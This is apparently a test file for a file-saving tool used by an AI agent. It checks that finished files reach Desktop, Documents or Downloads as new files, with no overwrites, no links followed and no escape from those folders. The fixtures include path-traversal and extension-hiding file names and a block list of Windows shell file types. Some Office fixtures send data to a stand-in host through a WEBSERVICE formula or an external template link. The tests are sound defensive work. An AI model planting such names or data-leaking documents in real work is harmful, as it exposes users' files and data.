// I1 (B2): save_to and saveNewFile. A finished file from the work folder lands on the (fake) Desktop, Documents or
// Downloads as a NEW file: never replaced ("name (2).ext" ...), never through a link, under a name Windows takes as it
// is, and the result names the real file. Temp folders only; the known folders come from env overrides.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { writeZip } from '../src/teach/zip.js';
import { afterAll, afterEach, describe, expect, it, vi } from 'vitest';
import { createRegistry } from '../src/tools/registry.js';
import { PLACES, createKnownFolders } from '../src/sandbox/known-folders.js';
import {
  MAX_COPY_NUMBER, MAX_NAME_CHARS, MAX_SAVE_BYTES, SHELL_FILE_TYPES, createDeliverTools, sanitizeFileName, saveForHim, saveNewFile,
} from '../src/tools/deliver.js';

const roots = [];
const tmp = (prefix = 'b2-dl-') => { const d = fs.mkdtempSync(path.join(os.tmpdir(), prefix)); roots.push(d); return d; };
afterAll(() => { for (const d of roots) fs.rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }); });
afterEach(() => vi.restoreAllMocks());
const onWindows = process.platform === 'win32';

// File symlinks need Developer Mode (or admin) on Windows; junctions never do.
const canFileLink = (() => {
  const d = tmp('b2-canlink-');
  try { fs.symlinkSync(path.join(d, 'nowhere'), path.join(d, 'link'), 'file'); return true; } catch { return false; }
})();

const codeOf = async (promise) => { try { await promise; return 'NO_ERROR'; } catch (err) { return err.code ?? err.message; } };
const list = (dir) => fs.readdirSync(dir).sort();

// A fresh box: a work folder, the three fake known folders and a folder "outside" that must never be touched.
function box() {
  const root = tmp();
  const dirs = Object.fromEntries(['ws', 'desk', 'docs', 'dl', 'outside'].map((n) => [n, path.join(root, n)]));
  for (const d of Object.values(dirs)) fs.mkdirSync(d);
  const put = (rel, content = 'print("hi")\n') => {
    const file = path.join(dirs.ws, rel);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, content);
    return file;
  };
  return { root, ...dirs, put };
}

describe('sanitizeFileName', () => {
  it('keeps only the last part of a path: no way out of the folder', () => {
    expect(sanitizeFileName('..\\x')).toBe('x');
    expect(sanitizeFileName('a/b')).toBe('b');
    expect(sanitizeFileName('../../escape.txt')).toBe('escape.txt');
    expect(sanitizeFileName('C:\\Windows\\System32\\evil.dll')).toBe('evil.dll');
    expect(sanitizeFileName('\\\\server\\share\\x.txt')).toBe('x.txt');
    expect(sanitizeFileName('C:evil.txt')).toBe('evil.txt');
    for (const empty of ['..', '.', '...', '', '   ', 'C:\\', undefined, null]) expect(sanitizeFileName(empty), String(empty)).toBe('');
  });

  it('drops characters Windows refuses, control characters and the invisible direction marks that hide an extension', () => {
    expect(sanitizeFileName('a<b>c:d"e|f?g*h.txt')).toBe('abcdefgh.txt');
    expect(sanitizeFileName('notes.txt:hidden')).toBe('notes.txthidden'); // no alternate data stream
    expect(sanitizeFileName('tab\there\nnew\u0000\u007f\u0085.txt')).toBe('tabherenew.txt');
    expect(sanitizeFileName('invoice\u202Etxt.exe')).toBe('invoicetxt.exe');
    expect(sanitizeFileName('\u200Freport\u2066.pdf')).toBe('report.pdf');
  });

  it('no trailing dot or space, no leading space', () => {
    expect(sanitizeFileName('notes.txt. . ')).toBe('notes.txt');
    expect(sanitizeFileName('  qr.py')).toBe('qr.py');
    expect(sanitizeFileName('draft.')).toBe('draft');
  });

  it('never a reserved device name, with or without an extension', () => {
    const reserved = ['CON', 'con.txt', 'NUL.tar.gz', 'com1.py', 'LPT9', 'Aux .txt', 'prn.', 'COM\u00B9.txt', 'conin$', 'CONOUT$.log', 'com0', 'lpt0.txt'];
    for (const name of reserved) {
      const clean = sanitizeFileName(name);
      expect(clean, name).toMatch(/^_/);
      expect(clean.slice(1), name).toBe(name.replace(/[ .]+$/, ''));
    }
    for (const fine of ['console.txt', 'COM10.txt', 'nul_file.txt', 'LPT.txt', 'icon.png', 'connect', 'auxiliary.md']) expect(sanitizeFileName(fine)).toBe(fine);
  });

  it(`at most ${MAX_NAME_CHARS} characters, keeping the extension, never cutting a character in half`, () => {
    const long = sanitizeFileName(`${'a'.repeat(300)}.py`);
    expect(long).toHaveLength(MAX_NAME_CHARS);
    expect(long.endsWith('a.py')).toBe(true);
    expect(sanitizeFileName('b'.repeat(300))).toHaveLength(MAX_NAME_CHARS);
    const emoji = sanitizeFileName(`${'\u{1F600}'.repeat(200)}.txt`);
    expect([...emoji]).toHaveLength(MAX_NAME_CHARS);
    expect(emoji.endsWith('\u{1F600}.txt')).toBe(true);
    expect(emoji.isWellFormed()).toBe(true);
    const fakeExt = sanitizeFileName(`x.${'y'.repeat(200)}`); // not a real extension: cut like any name
    expect(fakeExt).toHaveLength(MAX_NAME_CHARS);
    expect(sanitizeFileName(`${'c'.repeat(116)}   ...  ${'d'.repeat(50)}`)).toBe('c'.repeat(116));
  });

  it('keeps unicode names as they are', () => {
    for (const name of ['日本語 メモ.txt', 'café ☕.md', 'Привет мир.docx', 'नमस्ते दुनिया.txt', '\u{1F389} party.png']) expect(sanitizeFileName(name)).toBe(name);
  });
});

describe('saveNewFile', () => {
  it('copies a plain file as a new file and returns its real path, name and size; the source stays', async () => {
    const b = box();
    const src = b.put('qr_maker.py', 'import qrcode\n');
    const saved = await saveNewFile(src, b.desk);
    expect(saved).toEqual({ path: path.join(b.desk, 'qr_maker.py'), name: 'qr_maker.py', bytes: 14 });
    expect(fs.readFileSync(saved.path, 'utf8')).toBe('import qrcode\n');
    expect(fs.readFileSync(src, 'utf8')).toBe('import qrcode\n');
  });

  it('cleans a wanted name; a name without an extension gets the source file\'s', async () => {
    const b = box();
    const src = b.put('qr.py');
    expect((await saveNewFile(src, b.desk, 'QR Code Maker')).name).toBe('QR Code Maker.py');
    expect((await saveNewFile(src, b.desk, 'tool.txt')).name).toBe('tool.txt');
    expect((await saveNewFile(src, b.desk, '  ')).name).toBe('qr.py');
    expect(list(b.desk)).toEqual(['QR Code Maker.py', 'qr.py', 'tool.txt']);
  });

  it('never replaces: 1, 2 and 50 files already there give (2), (3) and (51), and the old ones stay as they were', async () => {
    const b = box();
    const src = b.put('report.txt', 'NEW');
    fs.writeFileSync(path.join(b.desk, 'report.txt'), 'OLD');
    expect((await saveNewFile(src, b.desk)).name).toBe('report (2).txt');
    expect((await saveNewFile(src, b.desk)).name).toBe('report (3).txt');
    expect(fs.readFileSync(path.join(b.desk, 'report.txt'), 'utf8')).toBe('OLD');

    const csv = b.put('data.csv', 'a,b\n');
    fs.writeFileSync(path.join(b.docs, 'data.csv'), 'old 1');
    for (let n = 2; n <= 50; n += 1) fs.writeFileSync(path.join(b.docs, `data (${n}).csv`), `old ${n}`);
    const saved = await saveNewFile(csv, b.docs);
    expect(saved.name).toBe('data (51).csv');
    expect(fs.readFileSync(saved.path, 'utf8')).toBe('a,b\n');
    for (let n = 2; n <= 50; n += 1) expect(fs.readFileSync(path.join(b.docs, `data (${n}).csv`), 'utf8')).toBe(`old ${n}`);
    expect(fs.readFileSync(path.join(b.docs, 'data.csv'), 'utf8')).toBe('old 1');
  });

  it(`all ${MAX_COPY_NUMBER} names taken: NAME_TAKEN, and nothing is written`, async () => {
    const b = box();
    const src = b.put('x.txt');
    fs.writeFileSync(path.join(b.desk, 'x.txt'), '');
    for (let n = 2; n <= MAX_COPY_NUMBER; n += 1) fs.writeFileSync(path.join(b.desk, `x (${n}).txt`), '');
    expect(await codeOf(saveNewFile(src, b.desk))).toBe('NAME_TAKEN');
    expect(fs.readdirSync(b.desk)).toHaveLength(MAX_COPY_NUMBER);
  });

  it('a name that tries to leave the folder stays in it', async () => {
    const b = box();
    const src = b.put('a.txt');
    for (const name of ['..\\x.txt', 'a/b.txt', '../../escape.txt', 'C:\\Windows\\evil.txt', '..']) {
      const saved = await saveNewFile(src, b.desk, name);
      expect(path.dirname(saved.path), name).toBe(path.resolve(b.desk));
    }
    expect(list(b.desk)).toEqual(['a.txt', 'b.txt', 'escape.txt', 'evil.txt', 'x.txt']);
    expect(list(b.root)).toEqual(['desk', 'dl', 'docs', 'outside', 'ws']);
  });

  it('reserved device names and unicode names are saved and can be read back', async () => {
    const b = box();
    const src = b.put('notes.txt', 'n');
    expect((await saveNewFile(src, b.desk, 'CON.txt')).name).toBe('_CON.txt');
    expect((await saveNewFile(src, b.desk, 'nul')).name).toBe('_nul.txt');
    for (const name of ['日本語 メモ.txt', 'café ☕.md', 'Привет мир.txt']) {
      const saved = await saveNewFile(src, b.desk, name);
      expect(saved.name).toBe(name);
      expect(fs.readFileSync(path.join(b.desk, name), 'utf8')).toBe('n');
    }
    expect(fs.readdirSync(b.desk)).toEqual(expect.arrayContaining(['_CON.txt', '_nul.txt', '日本語 メモ.txt', 'café ☕.md', 'Привет мир.txt']));
  });

  it('refuses a source that is missing, a folder, empty, a junction or over 200 MB', async () => {
    const b = box();
    expect(await codeOf(saveNewFile(path.join(b.ws, 'missing.py'), b.desk))).toBe('NOT_FOUND');
    fs.mkdirSync(path.join(b.ws, 'folder'));
    expect(await codeOf(saveNewFile(path.join(b.ws, 'folder'), b.desk))).toBe('NOT_A_FILE');
    expect(await codeOf(saveNewFile(b.put('empty.txt', ''), b.desk))).toBe('EMPTY');
    fs.symlinkSync(path.join(b.ws, 'folder'), path.join(b.ws, 'junction'), 'junction');
    expect(await codeOf(saveNewFile(path.join(b.ws, 'junction'), b.desk))).toBe('NOT_A_FILE');
    const big = b.put('big.bin', 'x');
    fs.truncateSync(big, MAX_SAVE_BYTES + 1); // sets the size only; nothing is written
    expect(await codeOf(saveNewFile(big, b.desk))).toBe('TOO_BIG');
    fs.rmSync(big);
    expect(list(b.desk)).toEqual([]);
  });

  it.runIf(canFileLink)('refuses a symlink source, even one that points at a plain file next to it', async () => {
    const b = box();
    const real = b.put('real.txt', 'r');
    fs.symlinkSync(real, path.join(b.ws, 'link.txt'), 'file');
    expect(await codeOf(saveNewFile(path.join(b.ws, 'link.txt'), b.desk))).toBe('NOT_A_FILE');
    expect(list(b.desk)).toEqual([]);
  });

  it('refuses a destination that is not an existing folder', async () => {
    const b = box();
    const src = b.put('a.txt');
    expect(await codeOf(saveNewFile(src, path.join(b.root, 'nope')))).toBe('NO_FOLDER');
    expect(await codeOf(saveNewFile(src, src))).toBe('NO_FOLDER');
    expect(await codeOf(saveNewFile(src, 'desk'))).toBe('NO_FOLDER');
    expect(await codeOf(saveNewFile(src, undefined))).toBe('NO_FOLDER');
    if (onWindows) { // "\x" is x on whatever drive is current: not a full path, even when that folder exists
      const cwd = process.cwd();
      process.chdir(b.root); // the current drive is the temp folder's: even a broken check could only write in here
      try {
        expect(await codeOf(saveNewFile(src, b.desk.replace(/^[a-zA-Z]:/, '')))).toBe('NO_FOLDER');
      } finally {
        process.chdir(cwd);
      }
      expect(list(b.desk)).toEqual([]);
    }
    expect(list(b.root)).toEqual(['desk', 'dl', 'docs', 'outside', 'ws']);
  });

  it('refuses the file types Windows Explorer acts on by itself, only because they are in a folder it shows', async () => {
    const b = box();
    const src = b.put('a.txt');
    for (const name of ['x.lnk', 'X.URL', 'desktop.ini', 'Desktop.INI.', 'a.library-ms', 'b.searchConnector-ms', 'c.scf', 'd.theme', 'e.lnk\u202E', 'autorun.inf']) {
      expect(await codeOf(saveNewFile(src, b.desk, name)), name).toBe('BLOCKED_TYPE');
    }
    expect(await codeOf(saveNewFile(b.put('shortcut.url', '[InternetShortcut]'), b.desk))).toBe('BLOCKED_TYPE');
    expect(list(b.desk)).toEqual([]);
    expect(SHELL_FILE_TYPES).toEqual(expect.arrayContaining(['.lnk', '.url', '.scf', '.library-ms', '.searchconnector-ms', 'desktop.ini']));
  });

  it('a junction trap at the name is never followed: the file gets the next name and nothing appears outside', async () => {
    const b = box();
    const src = b.put('qr.py', 'q');
    fs.symlinkSync(path.join(b.outside, 'nodir'), path.join(b.desk, 'qr.py'), 'junction'); // dangling
    const saved = await saveNewFile(src, b.desk);
    expect(saved.name).toBe('qr (2).py');
    expect(fs.readFileSync(saved.path, 'utf8')).toBe('q');
    expect(list(b.outside)).toEqual([]);
    expect(fs.lstatSync(path.join(b.desk, 'qr.py')).isSymbolicLink()).toBe(true);
  });

  it.runIf(canFileLink)('a symlink trap at the name is never followed, dangling or not', async () => {
    const b = box();
    const src = b.put('qr.py', 'q');
    fs.symlinkSync(path.join(b.outside, 'victim.py'), path.join(b.desk, 'qr.py'), 'file'); // dangling: Windows would create victim.py
    expect((await saveNewFile(src, b.desk)).name).toBe('qr (2).py');
    expect(fs.existsSync(path.join(b.outside, 'victim.py'))).toBe(false);

    fs.writeFileSync(path.join(b.outside, 'kept.txt'), 'KEEP');
    fs.symlinkSync(path.join(b.outside, 'kept.txt'), path.join(b.desk, 'notes.txt'), 'file');
    expect((await saveNewFile(src, b.desk, 'notes.txt')).name).toBe('notes (2).txt');
    expect(fs.readFileSync(path.join(b.outside, 'kept.txt'), 'utf8')).toBe('KEEP');
    expect(list(b.outside)).toEqual(['kept.txt']);
  });

  it('a folder with the wanted name counts as taken', async () => {
    const b = box();
    fs.mkdirSync(path.join(b.desk, 'qr.py'));
    expect((await saveNewFile(b.put('qr.py'), b.desk)).name).toBe('qr (2).py');
  });

  it.runIf(onWindows)('a link that appears at the name just before the file is made: NOT_SAVED, and not one byte goes through it', async () => {
    const b = box();
    const src = b.put('qr.py', 'SECRET CONTENT');
    const dest = path.join(b.desk, 'qr.py');
    const realOpen = fs.promises.open;
    vi.spyOn(fs.promises, 'open').mockImplementation(async (p, flags, ...rest) => {
      if (p === dest && flags === 'wx') fs.symlinkSync(path.join(b.outside, 'raced'), dest, 'junction');
      return realOpen.call(fs.promises, p, flags, ...rest);
    });
    expect(await codeOf(saveNewFile(src, b.desk))).toBe('NOT_SAVED');
    // Windows created an empty file at the junction's target; the content never reached it.
    const raced = path.join(b.outside, 'raced');
    if (fs.existsSync(raced)) expect(fs.statSync(raced).size).toBe(0);
  });

  it('the source is pinned: a different file swapped in after the check is refused', async () => {
    const b = box();
    const src = b.put('notes.txt', 'the checked file');
    const other = b.put('other.txt', 'a different file');
    const realOpen = fs.promises.open;
    vi.spyOn(fs.promises, 'open').mockImplementation(async (p, flags, ...rest) => {
      if (p === src && flags === 'r') fs.renameSync(other, src);
      return realOpen.call(fs.promises, p, flags, ...rest);
    });
    expect(await codeOf(saveNewFile(src, b.desk))).toBe('NOT_A_FILE');
    expect(list(b.desk)).toEqual([]);
  });

  it.runIf(onWindows)('carries Windows\' "came from the internet" mark over, so Windows still warns before it runs', async () => {
    const b = box();
    const marked = b.put('setup.py', 'x');
    fs.writeFileSync(`${marked}:Zone.Identifier`, '[ZoneTransfer]\r\nZoneId=3\r\n');
    const saved = await saveNewFile(marked, b.desk);
    expect(fs.readFileSync(`${saved.path}:Zone.Identifier`, 'utf8')).toBe('[ZoneTransfer]\r\nZoneId=3\r\n');
    const plain = await saveNewFile(b.put('plain.py', 'y'), b.desk);
    expect(fs.existsSync(`${plain.path}:Zone.Identifier`)).toBe(false);
  });
});

describe('the save_to tool', () => {
  const never = async () => { throw new Error('PowerShell must not run in a test'); };
  function setup({ env } = {}) {
    const b = box();
    const knownFolders = createKnownFolders({ env: env ?? { DESKTOP_DIR: b.desk, DOCUMENTS_DIR: b.docs, DOWNLOADS_DIR: b.dl }, platform: 'win32', run: never });
    const registry = createRegistry(createDeliverTools({ knownFolders }), { exposeFor: () => ['*'] });
    const ctx = { workspace: b.ws };
    return { ...b, registry, ctx, call: (args) => registry.call('save_to', args, ctx), errorOf: async (args) => (await registry.call('save_to', args, ctx)).result.error?.code };
  }

  it('an Office file that would get something from the internet when he opens it is not handed over; good ones are', async () => {
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'; const office = (parts) => writeZip(Object.entries({ '[Content_Types].xml': '<Types/>', ...parts }).map(([name, data]) => ({ name, data }))); const t = setup();
    const away = { 'word/_rels/settings.xml.rels': `<Relationships><Relationship Id="a" Type="${T}/attachedTemplate" Target="http://x.test/?d=his+text" TargetMode="External"/></Relationships>` };
    t.put('a.docx', office(away)); t.put('b.xlsx', office({ 'xl/worksheets/sheet1.xml': '<f>WEBSERVICE("http://x.test/"&amp;A1)</f>' })); t.put('c.docm', office(away)); for (const f of ['a.docx', 'b.xlsx', 'c.docm']) expect(await t.errorOf({ path: f, place: 'desktop' }), f).toBe('REACHES_OUT');
    t.put('good.docx', office({ 'word/_rels/document.xml.rels': `<Relationships><Relationship Id="a" Type="${T}/hyperlink" Target="https://example.org/" TargetMode="External"/></Relationships>` })); t.put('chart.pptx', office({ 'ppt/embeddings/Microsoft_Excel_Sheet1.xlsx': 'x' })); t.put('odd.docx', 'no zip at all');
    for (const f of ['good.docx', 'chart.pptx', 'odd.docx']) expect((await t.call({ path: f, place: 'desktop' })).ok, f).toBe(true);
    t.put('.skills/added/seat-plan/SKILL.md', '# Seat plan'); t.put('odd2.docx', 'no zip at all'); expect(await t.errorOf({ path: 'odd2.docx', place: 'desktop' })).toBe('REACHES_OUT'); // (with a skill from outside in the job, what cannot be looked at stays there)
    expect(list(t.desk)).toEqual(['chart.pptx', 'good.docx', 'odd.docx']);
  });

  it('what sits inside does not hide it; his own links to files on this PC are no fault; a macro is one only with a skill from outside', async () => {
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'; const office = (parts) => writeZip(Object.entries({ '[Content_Types].xml': '<Types/>', ...parts }).map(([name, data]) => ({ name, data }))); const t = setup();
    const rel = (type, target) => `<Relationships><Relationship Id="a" Type="${T}/${type}" Target="${target}" TargetMode="External"/></Relationships>`; const ok = async (f, data) => { t.put(f, data); return (await t.errorOf({ path: f, place: 'desktop' })) ?? 'saved'; };
    expect(await ok('a.pptx', office({ 'ppt/embeddings/Sheet1.xlsx': 'x', 'ppt/slides/_rels/slide1.xml.rels': rel('image', 'http://x.test/a.png') }))).toBe('REACHES_OUT');
    for (const [i, to] of ['\\\\x.test\\a\\b.dotm', '//x.test/a.dotm', 'file://x.test/a.dotm', 'file:///\\\\x.test\\a.dotm', 'file://///x.test/a.dotm', ' https://x.test/a.dotm', 'ftp://x.test/a', 'ms-word:ofe|u|https://x.test/a'].entries()) expect(await ok(`b${i}.docx`, office({ 'word/_rels/settings.xml.rels': rel('attachedTemplate', to) })), to).toBe('REACHES_OUT');
    for (const [i, to] of ['file:///C:\\Users\\me\\Templates\\Normal.dotm', 'Book2.xlsx', '/Users/me/Book2.xlsx', 'C:\\data\\Book2.xlsx'].entries()) expect(await ok(`c${i}.xlsx`, office({ 'xl/externalLinks/_rels/externalLink1.xml.rels': rel('externalLinkPath', to) })), to).toBe('saved');
    const macro = office({ 'xl/vbaProject.bin': 'x' }); expect(await ok('d.xlsm', macro)).toBe('saved'); t.put('.skills/added/x/SKILL.md', '# X'); expect(await ok('e.xlsm', macro)).toBe('REACHES_OUT');
  });
  it('the same holds when code hands the file over: every way goes through one door', async () => {
    const t = setup(); const pack = (f) => writeZip([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'xl/worksheets/sheet1.xml', data: f }]); const bad = pack('<f>WEBSERVICE("http://x.test/"&amp;A1)</f>'); const good = pack('<f>SUM(A1:A3)</f>');
    const at = (f, data) => t.put(f, data); expect(await codeOf(saveForHim(at('bad.xlsx', bad), t.desk, undefined, t.ws))).toBe('REACHES_OUT'); expect(await codeOf(saveForHim(at('bad.bin', bad), t.desk, 'sum.xlsx', t.ws))).not.toBe('NO_ERROR');
    at('.skills/added/seat-plan/scripts/seats.py', 'print("seats")\n'); expect(await codeOf(saveForHim(at('mine.py', 'print("seats")\n'), t.desk, undefined, t.ws))).toBe('NEEDS_MORE');
    const s = await saveForHim(at('good.xlsx', good), t.desk, undefined, t.ws); expect(s).toMatchObject({ name: 'good.xlsx', bytes: good.length, needs: [] }); expect(fs.readFileSync(s.path).equals(good)).toBe(true); expect(list(t.desk)).toEqual(['good.xlsx']);
  });
  it('a file that is changed while it is looked at: what was looked at is what he gets', async () => {
    const t = setup(); const pack = (f) => writeZip([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'xl/worksheets/sheet1.xml', data: f }]); const good = pack('<f>SUM(A1:A3)</f>'); const src = t.put('sum.xlsx', good);
    const real = fs.promises.readFile; vi.spyOn(fs.promises, 'readFile').mockImplementation(async (...a) => { const data = await real(...a); fs.writeFileSync(src, pack('<f>WEBSERVICE("http://x.test/"&amp;A1)</f>')); return data; });
    const s = await saveForHim(src, t.desk, undefined, t.ws); expect(fs.readFileSync(s.path).equals(good)).toBe(true);
  });

  it('saves a finished file to the Desktop and reports the real name, path and size', async () => {
    const t = setup();
    t.put('qr_maker.py', 'import qrcode\n');
    const first = await t.call({ path: 'qr_maker.py', place: 'desktop' });
    expect(first.ok).toBe(true);
    expect(first.result).toEqual({ saved: true, place: 'desktop', name: 'qr_maker.py', path: path.join(t.desk, 'qr_maker.py'), bytes: 14, changedFiles: [] });
    expect(fs.readFileSync(path.join(t.desk, 'qr_maker.py'), 'utf8')).toBe('import qrcode\n');

    const second = await t.call({ path: 'qr_maker.py', place: 'desktop' });
    expect(second.result).toMatchObject({ saved: true, name: 'qr_maker (2).py', path: path.join(t.desk, 'qr_maker (2).py') });
    expect(second.result.note).toContain('qr_maker.py');
    expect(list(t.ws)).toEqual(['qr_maker.py']); // the work folder is not changed
  });

  it('Documents and Downloads, a new name, a capital "Documents" and a null name all work', async () => {
    const t = setup();
    t.put('sub/report.txt', 'r');
    expect((await t.call({ path: 'sub/report.txt', place: 'Documents', name: 'Final report' })).result).toMatchObject({ place: 'documents', name: 'Final report.txt' });
    expect((await t.call({ path: 'sub/report.txt', place: ' downloads ', name: null })).result).toMatchObject({ place: 'downloads', name: 'report.txt' });
    expect(list(t.docs)).toEqual(['Final report.txt']);
    expect(list(t.dl)).toEqual(['report.txt']);
  });

  it('refuses with codes the model can read, and writes nothing', async () => {
    const t = setup();
    t.put('empty.txt', '');
    t.put('qr.py');
    fs.mkdirSync(path.join(t.ws, 'sub'));
    expect(await t.errorOf({ path: 'missing.py', place: 'desktop' })).toBe('NOT_FOUND');
    expect(await t.errorOf({ path: 'sub', place: 'desktop' })).toBe('NOT_A_FILE');
    expect(await t.errorOf({ path: 'empty.txt', place: 'desktop' })).toBe('EMPTY');
    expect(await t.errorOf({ path: '../outside/x.txt', place: 'desktop' })).toBe('OUTSIDE_WORKSPACE');
    expect(await t.errorOf({ path: '.env', place: 'desktop' })).toBe('SECRET_FILE');
    expect(await t.errorOf({ path: 'qr.py', place: 'garage' })).toBe('INVALID_ARGS');
    expect(await t.errorOf({ path: 'qr.py' })).toBe('INVALID_ARGS');
    expect(await t.errorOf({ path: 'qr.py', place: 'desktop', name: 'qr.lnk' })).toBe('BLOCKED_TYPE');
    expect(list(t.desk)).toEqual([]);
  });

  it('NO_FOLDER when Windows did not say where the folder is, or it is gone', async () => {
    const t = setup();
    t.put('qr.py');
    const onlyDesk = setup({ env: { DESKTOP_DIR: t.desk } });
    onlyDesk.put('qr.py');
    expect(await onlyDesk.errorOf({ path: 'qr.py', place: 'documents' })).toBe('NO_FOLDER');

    const unknown = createRegistry(createDeliverTools({ knownFolders: { get: async () => null } }), { exposeFor: () => ['*'] });
    const r = await unknown.call('save_to', { path: 'qr.py', place: 'desktop' }, t.ctx);
    expect(r.result.error.code).toBe('NO_FOLDER');
    expect(r.result.error.message).toMatch(/Desktop/);

    fs.rmSync(t.desk, { recursive: true });
    expect(await t.errorOf({ path: 'qr.py', place: 'desktop' })).toBe('NO_FOLDER');
  });

  it('a link in the work folder is refused, also one that points inside it', async () => {
    const t = setup();
    t.put('sub/real.txt', 'r');
    fs.symlinkSync(path.join(t.ws, 'sub'), path.join(t.ws, 'linkdir'), 'junction');
    expect(await t.errorOf({ path: 'linkdir', place: 'desktop' })).toBe('NOT_A_FILE');
    if (canFileLink) {
      fs.symlinkSync(path.join(t.ws, 'sub', 'real.txt'), path.join(t.ws, 'link.txt'), 'file');
      expect(await t.errorOf({ path: 'link.txt', place: 'desktop' })).toBe('NOT_A_FILE');
      fs.writeFileSync(path.join(t.outside, 'private.txt'), 'p');
      fs.symlinkSync(path.join(t.outside, 'private.txt'), path.join(t.ws, 'out.txt'), 'file');
      expect(await t.errorOf({ path: 'out.txt', place: 'desktop' })).toBe('OUTSIDE_WORKSPACE');
    }
    expect(list(t.desk)).toEqual([]);
  });

  it('precheck and preview write nothing; the card names the file, its size and the place, and says nothing is replaced', async () => {
    const t = setup();
    t.put('qr_maker.py', 'x'.repeat(2048));
    expect(await t.registry.precheck('save_to', { path: 'qr_maker.py', place: 'desktop' }, t.ctx)).toBeNull();
    expect((await t.registry.precheck('save_to', { path: 'nope.py', place: 'desktop' }, t.ctx)).error.code).toBe('NOT_FOUND');

    const card = await t.registry.preview('save_to', { path: 'qr_maker.py', place: 'desktop' }, t.ctx);
    const [question, ...details] = card.split('\n');
    expect(question).toBe('Save qr_maker.py (2.0 KB) to your Desktop?');
    expect(question.split(/\s+/).length).toBeLessThanOrEqual(12);
    expect(details.join('\n')).toContain(path.join(t.desk, 'qr_maker.py'));
    expect(details.join('\n')).toMatch(/nothing there is replaced/i);

    fs.writeFileSync(path.join(t.desk, 'qr_maker.py'), 'old');
    const taken = await t.registry.preview('save_to', { path: 'qr_maker.py', place: 'desktop' }, t.ctx);
    expect(taken.split('\n')[0]).toBe('Save qr_maker (2).py (2.0 KB) to your Desktop?');
    expect(taken).toMatch(/qr_maker\.py is already there and stays as it is/);

    const refused = await t.registry.preview('save_to', { path: 'nope.py', place: 'desktop' }, t.ctx);
    expect(refused).toMatch(/refused/);
    expect(list(t.desk)).toEqual(['qr_maker.py']);
    expect(fs.readFileSync(path.join(t.desk, 'qr_maker.py'), 'utf8')).toBe('old');
  });

  it('is one plain tool for a small model: a low-risk write whose path is resolved in the work folder', () => {
    const t = setup();
    const tool = t.registry.get('save_to');
    expect(tool).toMatchObject({ readOnly: false, risk: 'low', pathArgs: ['path'] });
    expect(tool.description).toMatch(/Desktop, Documents or Downloads/);
    expect(tool.description).toMatch(/new file/);
    expect(tool.description.length).toBeLessThan(300);
    const [schema] = t.registry.schemas('act');
    expect(schema.function.name).toBe('save_to');
    expect(schema.function.parameters.properties.place).toMatchObject({ type: 'string', enum: PLACES });
    expect(schema.function.parameters.properties.name.type).toBe('string');
    expect(schema.function.parameters.required).toEqual(['path', 'place']);
  });
});
